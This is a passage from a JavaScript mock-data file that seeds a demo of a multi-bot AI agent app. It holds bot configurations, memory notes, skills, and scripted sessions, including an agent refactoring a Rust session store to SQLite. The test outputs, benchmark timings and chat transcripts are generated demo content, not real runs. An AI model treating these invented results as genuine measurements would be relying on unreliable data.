        '- Every weekday at 08:00, brief me on the calendar, anything urgent in my inbox, and the news I follow',
        '- Ask Forge for build status and Scout for research instead of guessing',
        '- Confirm before sending anything on my behalf',
      ].join('\n'),
      permission: 'default', tools: 'assistant', allowed_tools: [], cwd: HOME,
      own_memory: true, share_user_profile: true, can_message: ['*'],
      created_at: t0 - 34 * DAY, updated_at: t0 - 2 * DAY,
    },
    {
      id: FORGE, name: 'Forge', handle: 'forge', avatar: '🔧', color: '#efb15a',
      role: 'Dev bot — builds, tests and ships code',
      personality: 'Blunt, terse engineer. As few words as possible; shows the command or the diff; says plainly when something is a bad idea.',
      instructions: [
        '- Work in ~/projects/tessera on a branch; never push to main',
        '- Run `cargo test --workspace` before calling anything done',
        '- Report build status to Nova when she asks',
        '- Flag flaky tests instead of silently retrying them',
      ].join('\n'),
      model: { provider: 'anthropic', model: 'claude-sonnet-5-5' }, thinking: 'high',
      permission: 'auto', tools: 'coding', allowed_tools: [], cwd: `${HOME}/projects/tessera`,
      own_memory: true, share_user_profile: false, can_message: ['nova'],
      machines: { default: 'no_access', each: { dev_desktop: 'allowed', dev_nas: 'allowed' } },
      created_at: t0 - 33 * DAY, updated_at: t0 - 6 * DAY,
    },
    {
      id: SCOUT, name: 'Scout', handle: 'scout', avatar: '🔭', color: '#5b9dff',
      role: 'Researcher — digs up sources and summarizes',
      personality: 'Curious and precise. Short summary first, every claim linked, and an honest confidence level.',
      instructions: [
        '- Prefer primary sources (docs, changelogs, papers) over blog posts',
        '- Every claim gets a link; say when sources disagree',
        '- Research only: never change files',
      ].join('\n'),
      model: { provider: 'anthropic', model: 'claude-haiku-5' },
      permission: 'read_only', tools: 'research', allowed_tools: [],
      own_memory: true, share_user_profile: true, can_message: [],
      machines: { default: 'no_access', each: { dev_desktop: 'read_only' } },
      created_at: t0 - 12 * DAY, updated_at: t0 - 12 * DAY,
    },
  ];
}
const seedMemory = () => ({
  memory: [
    '- Tessera is a Rust workspace (crates/core, proto, server, client, cli) with a Solid + Vite UI in apps/tessera/ui',
    '- Run `cargo test --workspace` before calling a task done; UI checks are `npm run typecheck`',
    '- Protocol types live in crates/proto; regenerate the TS bindings after changing them (docs/PROTOCOL.md)',
    '- The model server at 192.168.1.20 gets slow past ~32k tokens of context; prefer Sonnet for long refactors',
    '- Never push to main directly: branch, then summarize the diff',
  ].join('\n'),
  user: [
    '- Prefers concise answers with code over long explanations',
    '- Uses a Pixel Fold and a Linux desktop; test layouts at 360px and 840px widths',
    '- Timezone: Europe/Brussels',
    '- British spelling in prose, but not in code identifiers',
  ].join('\n§\n'),
  personal: '',
  pending_sort: 0,
  memory_limit: 2200,
  user_limit: 1375,
});
const seedSkills = () => [
  { name: 'rust-release', description: 'Cut a release: bump versions, update CHANGELOG.md, tag and push.', path: `${HOME}/.config/tessera/skills/rust-release/SKILL.md`, source: 'user', updated_at: Date.now() - 3 * DAY },
  { name: 'commit-message', description: 'Write a conventional commit message from the staged diff.', path: `${HOME}/.config/tessera/skills/commit-message/SKILL.md`, source: 'user', updated_at: Date.now() - 20 * DAY },
  { name: 'website-caddy-reverse-proxy-deploy', description: 'Build the static site, rsync it to the server keeping .well-known, reload Caddy and check that the page answers 200.', path: `${HOME}/.config/tessera/skills/website-caddy-reverse-proxy-deploy/SKILL.md`, source: 'user', updated_at: Date.now() - 2 * HOUR },
  { name: 'tessera-proto', description: 'Regenerate the TypeScript bindings after changing crates/proto.', path: `${HOME}/projects/tessera/.tessera/skills/tessera-proto/SKILL.md`, source: 'project', updated_at: Date.now() - 9 * DAY },
  { name: 'pdf', description: 'Extract text and tables from PDF files and summarize them.', path: `${HOME}/.claude/skills/pdf/SKILL.md`, source: 'extra', updated_at: Date.now() - 60 * DAY },
  { name: 'web-research', description: 'Search the web, read sources, and cite them in the answer.', path: `${HOME}/.claude/skills/web-research/SKILL.md`, source: 'extra', updated_at: Date.now() - 60 * DAY },
];
const seedDevices = (t0) => [
  { id: 'dev_local', name: 'This browser', created_at: t0 - 20 * DAY, last_seen: t0, current: false },
  { id: 'dev_fold', name: 'Pixel Fold', created_at: t0 - 41 * DAY, last_seen: t0 - 3 * HOUR, current: false, version: VERSION, platform: 'android-arm64' },
  { id: 'dev_work', name: 'Work laptop', created_at: t0 - 88 * DAY, last_seen: t0 - 6 * DAY, current: false },
];

// ─── seed: session DSL ──────────────────────────────────────────────────────
const U = (text) => ({ kind: 'user', content: [{ type: 'text', text }] });
const TH = (thinking) => ({ thinking });
const CALL = (id, call, args) => ({ id, call, args });
function A(...parts) {
  const content = parts.map((p) =>
    typeof p === 'string' ? { type: 'text', text: p }
      : p.thinking ? { type: 'thinking', text: p.thinking }
        : { type: 'tool_call', id: p.id, name: p.call, arguments: p.args });
  return { kind: 'assistant', content, model: undefined, usage: undefined, stop: content.some((c) => c.type === 'tool_call') ? 'tool_use' : 'stop' };
}
const R = (call_id, tool, text, extra = {}) => ({ kind: 'tool_result', call_id, tool, content: [{ type: 'text', text }], is_error: false, ...extra });
/** A user entry written by a bot (channels, DMs). */
const UB = (author, text) => ({ ...U(text), author });
/** An assistant entry spoken by `bot` (uses the bot's model when it has one). */
const BA = (bot, ...parts) => ({ ...A(...parts), ...(bot.model ? { model: { ...bot.model } } : {}), author: bot.id });
const NOTICE = (level, text) => ({ kind: 'notice', level, text });
/** engine.rs: the "learned from this conversation" notice after a memory review (`learned` since the whiteboard release). */
const LEARNED = (items) => ({
  kind: 'notice', level: 'info', learned: items,
  text: `Learned from this conversation — ${items.map((l) => `${{ profile: 'about you', note: 'note', skill: 'skill' }[l.kind]}: ${l.text}`).join('; ')}`,
});
const COMPACTION = (summary, first_kept_seq, tokens_before, tokens_after) => ({ kind: 'compaction', summary, first_kept_seq, tokens_before, tokens_after });
const numbered = (src, start = 1) => src.split('\n').map((l, i) => `${String(start + i).padStart(6)}\t${l}`).join('\n');
const emptyLedger = () => ({ goal: '', constraints: [], plan: [], decisions: [], open_questions: [], artifacts: [], notes: [], done_criteria: [], criteria: [] });
/** A user entry the harness wrote ("[Completion check] …", "[Harness restarted] …"). */
const UH = (text) => ({ ...U(text), author: 'harness' });
/** tools/meta.rs `completion_note`: what is still open, then how to answer (a bare ✓ when nothing is left). */
const CHECK_NOTE = (open) => `[Completion check] Still open in the task ledger:\n${open}\nIf these are done, record it with \`task\` (\`verify\` with evidence, or \`update\`). If one is unmet and you can fix it now, keep working. Otherwise (done, or left open on purpose) reply with only ✓ — your answer above stands.`;

/**
 * `steers` / `followups`: messages waiting for a busy agent, `{ content, author? }` (author: "goal" or
 * "subagent:<id>" for harness notes, which are never shown in `queued`). `batches`: background subagent runs.
 */
const approvalBorn = new WeakMap();
/** An old card can only be allowed once; nothing else on it changes (engine.rs `Pending::shown_request`). */
const GRANTS = 15 * 60_000;
function agedApproval(waiting) {
  const { covers, covers_short, ...request } = waiting;
  const once = !!request.once || Date.now() - (approvalBorn.get(waiting) ?? Date.now()) >= GRANTS;
  return { ...request, once, ...(once || !covers ? {} : { covers, covers_short }) };
}
/** A chat's new mode decides what waits in it again: YOLO runs it, Read-only refuses it (engine.rs `ask_approval_as`). */
function askAgain(rec) {
  for (const req of [...rec.approvals]) {
    const decision = rec.info.permission === 'read_only' ? req.tool !== 'folder_setup' && 'refused' : rec.info.permission === 'auto' && !approvalRule.get(req)?.always ? 'allow' : null;
    if (!decision) continue;
    rec.approvals = rec.approvals.filter((a) => a !== req);
    broadcast({ type: 'approval_resolved', session_id: rec.info.id, request_id: req.id, decision: decision === 'allow' ? 'allow' : 'deny' });
    rec.info.status = 'running';
    rec.turn?.resolveApproval(req.id, decision);
  }
}
const approvalRule = new WeakMap();
/** Everything allowed for the rest of a chat ends, its helpers' own too (engine/grants.rs). */
function endAllowed(rec) {
  for (const r of state.sessions.values()) if ((r === rec || r.info.parent_id === rec.info.id) && r.info.allowed) {
    delete r.info.allowed;
    if (r !== rec) emitSession(r);
  }
}
/** Who answered a card, and what (`answered_late`). */
function settledFor(rec, id, decision, conn) {
  const { by, was } = rec.settled?.get(id) ?? {};
  if (!was) return notFound(`No pending approval ${id}`);
  if ((was === 'deny') === (decision === 'deny')) return null;
  const device = by !== conn?.deviceId && state.devices.find((d) => d.id === by)?.name;
  return conflict(`Already ${was === 'deny' ? 'denied' : 'allowed'} ${device ? `on ${device}` : 'by you'}.`);
}

function newRecord(info, entries = []) {
  return {
    info, entries, seq: info.last_seq, steers: [], followups: [], sendNow: [], approvals: [], turn: null, compactTimer: null,
    batches: [], untitled: false,
    undone: [], // file changes a files-only rewind put back: { after, until, paths } (seq ranges)
  };
}
const countSteps = (entries) => entries.reduce((n, e) => n + (e.kind === 'assistant' ? e.content.filter((p) => p.type === 'tool_call').length : 0), 0);
function seedSession(def, providers) {
  const { id, title, kind = 'chat', cwd = `${HOME}/projects/tessera`, model, thinking = 'medium', permission = 'default',
    status = 'idle', pinned = false, archived = false, created, updated, items, task, bot_id, members = [], parent_id, parent_call, helper_owner, role } = def;
  const window = windowFor(model, providers);
  const n = items.length;
  let ctx = BASE_CONTEXT;
  const entries = items.map((body, i) => {
    const ts = n === 1 ? updated : Math.round(created + ((updated - created) * i) / (n - 1));
    const e = { seq: i + 1, ts, ...body };
    // A subagent's task comes from the agent that started it (its bot, or the chat), as the engine records it.
    if (i === 0 && kind === 'subagent' && parent_id && e.kind === 'user' && !e.author) e.author = bot_id ?? `chat:${parent_id}`;
    if (e.kind === 'assistant') {
      e.model = { ...(e.model ?? model) };
      if (!e.author && bot_id) e.author = bot_id; // bot chats and DMs: the bot speaks
      e.usage = stepUsage(ctx, 20 + e.content.reduce((a, p) => a + tok(p.type === 'tool_call' ? JSON.stringify(p.arguments) : p.text), 0), e.model);
    }
    ctx = e.kind === 'compaction' ? e.tokens_after : ctx + entryTokens(e);
    return e;
  });
  const r = recalc(entries, window);
  const info = {
    id, title, kind, cwd, model: { ...model }, thinking, permission, status, ...(parent_id ? { parent_id } : {}), ...(parent_call ? { parent_call } : {}), ...(helper_owner ? { helper_owner } : {}), ...(role ? { role } : {}),
    ...(bot_id ? { bot_id } : {}), members: [...members], created_at: created, updated_at: updated,
    last_seq: r.last_seq, usage: r.usage, context: r.context, pinned, archived, preview: r.preview, ...(task ? { task } : {}),
    private: false, steps: countSteps(entries), fast: false,
  };
  const rec = newRecord(info, entries);
  if (AT_WORK.has(status)) rec.worksSince = entries.findLast(startsWork)?.ts;
  tellNow(rec);
  return rec;
}

// ─── seed content: the rich "SQLite" session ────────────────────────────────
const STORE_RS = md`
use std::fs::{File, OpenOptions};
use std::io::{BufRead, BufReader, Write};
use std::path::PathBuf;

use tessera_proto::{Entry, SessionInfo};

pub struct JsonlStore {
    dir: PathBuf,
}

impl JsonlStore {
    pub fn open(dir: PathBuf) -> anyhow::Result<Self> {
        std::fs::create_dir_all(&dir)?;
        Ok(Self { dir })
    }

    fn path(&self, session: &str) -> PathBuf {
        self.dir.join(format!("{session}.jsonl"))
    }

    pub fn append(&self, session: &str, entry: &Entry) -> anyhow::Result<()> {
        let mut f = OpenOptions::new().create(true).append(true).open(self.path(session))?;
        serde_json::to_writer(&mut f, entry)?;
        f.write_all(b"\\n")?;
        Ok(())
    }

    pub fn entries_since(&self, session: &str, since: u64) -> anyhow::Result<Vec<Entry>> {
        let f = BufReader::new(File::open(self.path(session))?);
        let mut out = Vec::new();
        for line in f.lines() {
            let entry: Entry = serde_json::from_str(&line?)?;
            if entry.seq > since {
                out.push(entry);
            }
        }
        Ok(out)
    }
}`;
const STORE_OLD = md`
pub struct JsonlStore {
    dir: PathBuf,
}

impl JsonlStore {
    pub fn open(dir: PathBuf) -> anyhow::Result<Self> {
        std::fs::create_dir_all(&dir)?;
        Ok(Self { dir })
    }`;
const STORE_NEW = md`
pub struct SqliteStore {
    conn: Arc<Mutex<Connection>>,
}

impl SqliteStore {
    pub fn open(path: PathBuf) -> anyhow::Result<Self> {
        let conn = Connection::open(path)?;
        conn.pragma_update(None, "journal_mode", "WAL")?;
        conn.pragma_update(None, "synchronous", "NORMAL")?;
        conn.execute_batch(include_str!("../migrations/0001_init.sql"))?;
        Ok(Self { conn: Arc::new(Mutex::new(conn)) })
    }`;
const STORE_DIFF = md`
--- a/crates/core/src/store.rs
+++ b/crates/core/src/store.rs
@@ -4,13 +4,16 @@ use std::path::PathBuf;
 
 use tessera_proto::{Entry, SessionInfo};
 
-pub struct JsonlStore {
-    dir: PathBuf,
+pub struct SqliteStore {
+    conn: Arc<Mutex<Connection>>,
 }
 
-impl JsonlStore {
-    pub fn open(dir: PathBuf) -> anyhow::Result<Self> {
-        std::fs::create_dir_all(&dir)?;
-        Ok(Self { dir })
+impl SqliteStore {
+    pub fn open(path: PathBuf) -> anyhow::Result<Self> {
+        let conn = Connection::open(path)?;
+        conn.pragma_update(None, "journal_mode", "WAL")?;
+        conn.pragma_update(None, "synchronous", "NORMAL")?;
+        conn.execute_batch(include_str!("../migrations/0001_init.sql"))?;
+        Ok(Self { conn: Arc::new(Mutex::new(conn)) })
     }
 
`;
const CORE_TESTS = [
  'agent::tests::abort_reports_partial_message', 'agent::tests::follow_up_runs_after_turn',
  'agent::tests::steer_injects_after_tool_batch', 'approvals::tests::rm_outside_allowlist_asks',
  'compaction::tests::keeps_task_ledger_verbatim', 'compaction::tests::summary_respects_budget',
  'store::tests::append_assigns_increasing_seq', 'store::tests::fork_copies_prefix',
  'store::tests::since_seq_returns_tail', 'tools::bash::tests::streams_output_chunks',
  'tools::edit::tests::produces_unified_diff', 'tools::edit::tests::rejects_ambiguous_old_string',
];
const testBlock = (bin, names, secs) => [
  `     Running ${bin}`, '', `running ${names.length} tests`, ...names.map((n) => `test ${n} ... ok`), '',
  `test result: ok. ${names.length} passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in ${secs}s`, '',
].join('\n');
const CORE_TEST_OUTPUT = [
  '   Compiling tessera-core v0.1.0 (/home/user/projects/tessera/crates/core)',
  '    Finished `test` profile [unoptimized + debuginfo] target(s) in 7.94s',
  testBlock('unittests src/lib.rs (target/debug/deps/tessera_core-3b1f0c9a8e2d4f61)',
    [...CORE_TESTS, 'store::tests::since_seq_uses_index', 'store::tests::wal_mode_enabled'].sort(), '0.44'),
  '   Doc-tests tessera_core', '', 'running 0 tests', '',
  'test result: ok. 0 passed; 0 failed; 0 ignored; 0 measured; 0 filtered out; finished in 0.00s',
].join('\n');
// ─── seed content: the health-check session (files to rewind) ───────────────
const ROUTER_RS = md`
use axum::routing::{get, post};
use axum::Router;

use crate::{api, pair, ws, AppState};

pub fn router(state: AppState) -> Router {
    Router::new()
        .route("/api/ws", get(ws::upgrade))
        .route("/api/pair", post(pair::pair))
        .route("/api/info", get(api::info))
        .with_state(state)
}`;
const HEALTH_RS = md`
//! \`GET /healthz\`: is the store answering, and which providers can we reach?

use axum::extract::State;
use axum::http::StatusCode;
use axum::Json;
use serde::Serialize;

use crate::AppState;

#[derive(Serialize)]
pub struct Health {
    store: bool,
    providers: Vec<ProviderHealth>,
}

#[derive(Serialize)]
pub struct ProviderHealth {
    id: String,
    reachable: bool,
}

pub async fn healthz(State(state): State<AppState>) -> (StatusCode, Json<Health>) {
    let store = state.engine.store().ping().is_ok();
    let providers = state.engine.provider_status().await
        .into_iter()
        .map(|(id, reachable)| ProviderHealth { id, reachable })
        .collect();
    let code = if store { StatusCode::OK } else { StatusCode::SERVICE_UNAVAILABLE };
    (code, Json(Health { store, providers }))
}`;
const READY_RS = md`
//! \`GET /readyz\`: 503 until the store's migrations are done.

use std::time::Duration;

use axum::extract::State;
use axum::http::StatusCode;

use crate::AppState;

pub const READY_TIMEOUT_SECS: u64 = 5;

pub async fn readyz(State(state): State<AppState>) -> StatusCode {
    let wait = Duration::from_secs(READY_TIMEOUT_SECS);
    match tokio::time::timeout(wait, state.engine.store().migrated()).await {
        Ok(Ok(())) => StatusCode::OK,
        _ => StatusCode::SERVICE_UNAVAILABLE,
    }
}`;
const READY_TEST = md`
use tessera_server::testing::TestServer;

#[tokio::test]
async fn readyz_waits_for_migrations() {
    let srv = TestServer::start_paused_migrations().await;
    assert_eq!(srv.get("/readyz").await.status(), 503);
    srv.finish_migrations().await;
    assert_eq!(srv.get("/readyz").await.status(), 200);
}`;
const HEALTH_ROUTE_DIFF = md`
--- a/crates/server/src/router.rs
+++ b/crates/server/src/router.rs
@@ -1,13 +1,14 @@
 use axum::routing::{get, post};
 use axum::Router;
 
-use crate::{api, pair, ws, AppState};
+use crate::{api, health, pair, ws, AppState};
 
 pub fn router(state: AppState) -> Router {
     Router::new()
         .route("/api/ws", get(ws::upgrade))
         .route("/api/pair", post(pair::pair))
         .route("/api/info", get(api::info))
+        .route("/healthz", get(health::healthz))
         .with_state(state)
 }`;
const READY_ROUTE_DIFF = md`
--- a/crates/server/src/router.rs
+++ b/crates/server/src/router.rs
@@ -1,14 +1,15 @@
 use axum::routing::{get, post};
 use axum::Router;
 
-use crate::{api, health, pair, ws, AppState};
+use crate::{api, health, pair, ready, ws, AppState};
 
 pub fn router(state: AppState) -> Router {
     Router::new()
         .route("/api/ws", get(ws::upgrade))
         .route("/api/pair", post(pair::pair))
         .route("/api/info", get(api::info))
         .route("/healthz", get(health::healthz))
+        .route("/readyz", get(ready::readyz))
         .with_state(state)
 }`;
const SERVER_BUILD = [
  '   Compiling tessera-server v0.1.0 (/home/user/projects/tessera/crates/server)',
  '    Finished `test` profile [unoptimized + debuginfo] target(s) in 5.12s',
];
const HEALTH_TEST_OUTPUT = [
  ...SERVER_BUILD,
  testBlock('unittests src/lib.rs (target/debug/deps/tessera_server-9c2e7f1a0b4d3e58)', ['health::tests::healthz_reports_store_and_providers', 'health::tests::healthz_is_503_without_store'], '0.08'),
].join('\n');
const READY_TEST_OUTPUT = [
  ...SERVER_BUILD,
  testBlock('unittests src/lib.rs (target/debug/deps/tessera_server-9c2e7f1a0b4d3e58)', ['health::tests::healthz_is_503_without_store', 'health::tests::healthz_reports_store_and_providers', 'pair::tests::expired_code_is_rejected', 'pair::tests::pairs_with_valid_code', 'ws::tests::lagged_receiver_resyncs'], '0.21'),
  testBlock('tests/ready.rs (target/debug/deps/ready-4f0d2a9c7e1b3a66)', ['readyz_waits_for_migrations'], '0.35'),
].join('\n');

const RICH_SUMMARY = md`
## Summary of earlier conversation

**Goal:** replace the JSONL session store in \`tessera-core\` with SQLite while keeping the \`SessionStore\` trait API unchanged.

**Done so far**
- Read \`crates/core/src/store.rs\`: one JSONL file per session; \`entries_since\` scanned the whole file
- Added \`SqliteStore\` (rusqlite, bundled, WAL) and \`migrations/0001_init.sql\` with \`PRIMARY KEY (session_id, seq)\`
- \`cargo test -p tessera-core\`: 14 passed, including \`since_seq_uses_index\`

**Next**
- Import existing JSONL sessions on first start
- Move search to an FTS5 virtual table

**Decisions**
- Bundled SQLite so Android builds have no system dependency
- One database per server home, not per session
`;
const RICH_FINAL = md`
## SQLite session store: done

Sessions now live in a single \`sessions.db\` under the server home. The \`SessionStore\` trait is unchanged, so nothing outside \`tessera-core\` had to move.

**What changed**

- \`SqliteStore\` replaces \`JsonlStore\` (WAL mode, \`synchronous = NORMAL\`, bundled SQLite so Android builds don't depend on a system library)
- \`entries\` uses \`(session_id, seq)\` as its primary key, so \`since_seq\` reads are an index range scan
- On first start, existing \`*.jsonl\` sessions are imported in one transaction and the originals move to \`sessions.jsonl.bak/\`
- Search goes through an FTS5 table that triggers keep in sync with \`entries\`

~~~rust
pub fn entries_since(&self, session: &str, since: u64) -> anyhow::Result<Vec<Entry>> {
    let conn = self.conn.lock().unwrap();
    let mut stmt = conn.prepare_cached(
        "SELECT body FROM entries WHERE session_id = ?1 AND seq > ?2 ORDER BY seq",
    )?;
    let rows = stmt.query_map(params![session, since as i64], |r| r.get::<_, String>(0))?;
    rows.map(|body| Ok(serde_json::from_str(&body?)?)).collect()
}
~~~

| Operation | JSONL (before) | SQLite (after) |
|---|---:|---:|
| Open a 5k-entry session | 184 ms | 9 ms |
| \`since_seq\` tail read | 171 ms | 0.4 ms |
| Append one entry | 0.08 ms | 0.11 ms |
| Search across 300 sessions | 2.9 s | 21 ms |

Appends are marginally slower because of the fsync on commit; that's the price of not losing the last entry in a crash. Readers never block the writer in WAL mode (see the [SQLite WAL documentation](https://www.sqlite.org/wal.html)), so the UI can page through history while a turn is streaming.

Still open: whether to delete \`sessions.jsonl.bak/\` after a release or two, and the Android benchmark, which is blocked on a device build.
`;
const RICH_TASK = {
  goal: 'Replace the JSONL session store with SQLite without changing the SessionStore API',
  constraints: ['SessionStore trait API must not change', 'No blocking I/O on the async runtime: wrap store calls in spawn_blocking'],
  plan: [
    { text: 'Read the current JSONL store and the SessionStore trait', status: 'done' },
    { text: 'Implement SqliteStore (WAL, (session_id, seq) primary key)', status: 'done' },
    { text: 'Import existing JSONL sessions on first start', status: 'in_progress' },
    { text: 'Move search to an FTS5 index', status: 'pending' },
    { text: 'Benchmark on Android', status: 'blocked' },
  ],
  decisions: ['Use rusqlite with the bundled feature so Android builds need no system SQLite', 'One database per server home, not one per session'],
  open_questions: ['Delete the JSONL backup after migration, or keep it for a release?', 'Is spawn_blocking enough on Android, or do we need a dedicated writer thread?'],
  artifacts: ['crates/core/src/store.rs', 'crates/core/migrations/0001_init.sql'],
  notes: ['Android benchmark is blocked until the Tauri Android build works again'],
  done_criteria: ['cargo test --workspace passes', 'Existing sessions load after migration', 'EXPLAIN QUERY PLAN shows the since_seq read using the primary key'],
  criteria: [
    { status: 'met', evidence: 'cargo test --workspace: 21 passed, 0 failed' },
    { status: 'unverifiable', evidence: 'No pre-migration sessions on this machine to try it with' },
    { status: 'met', evidence: 'SEARCH entries USING PRIMARY KEY (session_id=? AND seq>?)' },
  ],
};

// ─── seed content: long transcript (lazy-rendering stress test) ─────────────
const LT_TOPICS = [
  'How do I make a struct cloneable when one field is a Box<dyn Fn()>?',
  'What does #[serde(flatten)] do with unknown fields?',
  'Is tokio::sync::Mutex ever better than std::sync::Mutex?',
  'Explain impl Trait in argument position versus return position.',
  'How should I structure error types for a library crate?',
  'Why does SolidJS not re-run my component function?',
  'What is a good way to debounce resize events in Solid?',
  "How do I stream a child process's stdout line by line in tokio?",
  'Give me a checklist for reviewing a WebSocket reconnect implementation.',
  'What are the trade-offs of WAL mode in SQLite?',
  'How do I property-test a sequence number allocator?',
  'Can container queries replace my media queries for the chat layout?',
  'How do I cancel an in-flight fetch when a Solid component unmounts?',
  'What does Pin<&mut Self> actually guarantee?',
  'serde_json::Value or a typed enum for tool arguments?',
  'How do I measure frame drops while scrolling a long list in Chrome?',
  'Should markdown rendering happen in a Web Worker?',
  'Explain backpressure in a tokio broadcast channel.',
  'How do I make cargo test output less noisy in CI?',
  'Cleanest way to share types between Rust and TypeScript?',
];
const LT_OPENERS = [
  'Good question: the answer depends mostly on who owns the data.',
  'Short version: prefer the simplest option until profiling says otherwise.',
  'This comes up a lot, and the docs are vague about it.',
  'There are two reasonable approaches, and they trade flexibility for predictability.',
  'The key detail is *when* the value is created, not where it is stored.',
  'It works, but only if you are careful about cancellation.',
];
const LT_BULLETS = [
  'Keep the public API small; adding is easy, removing breaks callers',
  'Measure with a release build, because debug timings are misleading',
  'Write the failing test first so you know the fix is real',
  'Prefer explicit state transitions over boolean flags',
  'Log at the boundary, not in every helper',
  'Treat cancellation as a first-class path, not an afterthought',
  'Document the invariant right next to the code that relies on it',
  'Never hold a lock across an `.await`',
];
const LT_SNIPPETS = [
  ['rust', 'let (tx, mut rx) = tokio::sync::mpsc::channel::<Event>(256);\ntokio::spawn(async move {\n    while let Some(ev) = rx.recv().await {\n        sink.send(ev).await?;\n    }\n    anyhow::Ok(())\n});'],
  ['ts', 'const [items, setItems] = createSignal<Entry[]>([]);\ncreateEffect(on(sessionId, async (id) => {\n  const snap = await rpc("get_session", { session_id: id });\n  setItems(snap.entries);\n}));'],
  ['sh', 'cargo test --workspace -- --test-threads=1 2>&1 | tee test.log\ngrep -E "^test .* FAILED" test.log'],
  ['css', '.chat { container-type: inline-size; }\n@container (min-width: 720px) {\n  .chat .sidebar { display: block; }\n}'],
  ['rust', '#[derive(Debug, thiserror::Error)]\npub enum StoreError {\n    #[error("session {0} not found")]\n    NotFound(String),\n    #[error(transparent)]\n    Sqlite(#[from] rusqlite::Error),\n}'],
];
const LT_TABLES = [
  '| Approach | When to use | Cost |\n|---|---|---|\n| `std::sync::Mutex` | Short critical sections, no `.await` inside | Cheapest |\n| `tokio::sync::Mutex` | Guard must live across `.await` | Slower, fair queue |\n| Actor + channel | Complex state, many writers | More code |',
  '| Option | Pros | Cons |\n|---|---|---|\n| Main thread | Simple | Blocks scrolling on huge messages |\n| Web Worker | Never janks | Serialization overhead |\n| Incremental | Best of both | Hardest to get right |',
  '| Signal | Re-runs | Typical use |\n|---|---|---|\n| `createSignal` | Readers only | Local state |\n| `createMemo` | When deps change | Derived values |\n| `createResource` | On source change | Async data |',
];
const LT_CLOSERS = [
  'Happy to go deeper on any of these.',
  'If you paste the actual code I can be more specific.',
  'That should be enough to unblock you.',
  'Tell me if the trade-off goes the other way in your case.',
];
function longTranscript() {
  const rnd = mulberry32(9110);
  const pick = (arr) => arr[Math.floor(rnd() * arr.length)];
  const fence = ([lang, code]) => '```' + lang + '\n' + code + '\n```';
  const bullets = (n) => [...LT_BULLETS].sort(() => rnd() - 0.5).slice(0, n).map((b) => `- ${b}`).join('\n');
  const items = [];
  for (let i = 0; i < 150; i++) {
    const topic = LT_TOPICS[i % LT_TOPICS.length];
    items.push(U(`Q${i + 1}: ${topic}`));
    const r = rnd();
    let a;
    if (r < 0.25) a = `${pick(LT_OPENERS)} ${pick(LT_CLOSERS)}`;
    else if (r < 0.5) a = `${pick(LT_OPENERS)}\n\n${bullets(3)}\n\n${pick(LT_CLOSERS)}`;
    else if (r < 0.72) a = `${pick(LT_OPENERS)}\n\n${fence(pick(LT_SNIPPETS))}\n\n${pick(LT_CLOSERS)}`;
    else if (r < 0.86) a = `${pick(LT_OPENERS)}\n\n${pick(LT_TABLES)}\n\n${pick(LT_CLOSERS)}`;
    else {
      a = `## Answer ${i + 1}\n\n${pick(LT_OPENERS)} ${pick(LT_OPENERS)}\n\n1. Reproduce it in isolation\n2. Decide who owns the state\n3. Make the change and measure\n\n` +
        `${fence(pick(LT_SNIPPETS))}\n\n${bullets(4)}\n\n> Rule of thumb: if it is hard to test, the boundary is in the wrong place.\n\n${pick(LT_CLOSERS)}`;
    }
    items.push(i % 9 === 4 ? A(TH(`Question ${i + 1}: "${topic}". Keep it practical and short; an example beats theory here.`), a) : A(a));
  }
  return items;
}

// ─── seed: sessions ─────────────────────────────────────────────────────────
function seedSessions(t0, providers, bots) {
  // All of it is today's and in its order at any hour: what the day has room for keeps its time, the rest shares its first tenth.
  const day = t0 - new Date(t0).setHours(0, 0, 0, 0), room = day * 0.9;
  const today = (ago) => Math.round(t0 - (ago <= room || day >= 6 * HOUR ? ago : room + (day - room) * Math.min(1, (ago - room) / (6 * HOUR - room))));
  // A chat with times of its own ends at its place in today, and began as long before as it took.
  const began = (ago, took) => today(ago - took) - took;
  const ago = (ms) => t0 - ms;
  const jobRun = lastDailyAt(t0, 3, 0);
  const sonnet = { provider: 'anthropic', model: 'claude-sonnet-5-5' };
  const haiku = { provider: 'anthropic', model: 'claude-haiku-5' };
  const qwen = { provider: 'local', model: 'qwen3-32b' };
  const gemma = { provider: 'local', model: 'gemma-4-12b' };
  const gpt = { provider: 'openai-codex', model: 'gpt-5.5' };
  const S = (def) => seedSession(def, providers);
  return [
    S({
      id: 'ses_8c1f2a9d4e70', title: 'Refactor session store to SQLite', model: sonnet, thinking: 'high', pinned: true,
      created: today(3 * HOUR), updated: today(25 * MIN), task: { ...RICH_TASK, updated_at: today(25 * MIN) },
      items: [
        U('The session store is still a pile of JSONL files under `~/.local/share/tessera/sessions`. Refactor it to SQLite (rusqlite, WAL mode). Keep the `SessionStore` trait API unchanged and make sure `since_seq` reads are indexed.'),
        A(TH('The store is append-only JSONL, one file per session, so since_seq means reading and filtering the whole file: O(n) on every reconnect. Before changing anything I need the trait surface and how fork and search use it. rusqlite with the bundled feature avoids depending on a system libsqlite on Android.'),
          "I'll start by reading the current store implementation.",
          CALL('call_01', 'read', { path: 'crates/core/src/store.rs' })),
        R('call_01', 'read', numbered(STORE_RS)),
        A(TH('Only open/append/entries_since touch the file layout, so the swap is contained. Schema goes in migrations/0001_init.sql with PRIMARY KEY (session_id, seq), which makes the since_seq read a range scan. Imports for rusqlite and Arc/Mutex get added separately.'),
          'The trait surface is small, so the swap is contained. Replacing `JsonlStore` with a `SqliteStore`; the schema lives in `migrations/0001_init.sql` with `(session_id, seq)` as the primary key.',
          CALL('call_02', 'edit', { path: 'crates/core/src/store.rs', old_string: STORE_OLD, new_string: STORE_NEW })),
        R('call_02', 'edit', 'Edited crates/core/src/store.rs: 1 replacement (+9 −4)', { details: { diff: STORE_DIFF } }),
        A('Now the tests.', CALL('call_03', 'bash', { command: 'cargo test -p tessera-core' })),
        R('call_03', 'bash', CORE_TEST_OUTPUT, { details: { exit_code: 0 } }),
        A('All 14 tests in `tessera-core` pass, including the new `since_seq_uses_index`, which checks that `EXPLAIN QUERY PLAN` reports `SEARCH entries USING PRIMARY KEY`.'),
        U('Nice. Also migrate existing JSONL sessions on first start, and switch search over to FTS5.'),
        COMPACTION(RICH_SUMMARY, 9, 182340, 31022),
        NOTICE('warning', 'anthropic: 529 overloaded, retried after 4.0s (attempt 2 of 5)'),
        NOTICE('warning', 'anthropic/claude-sonnet-5-5 failed (529 overloaded: the service is temporarily overloaded, try again later); continuing with openai-codex/gpt-5.5 for the rest of this turn.'),
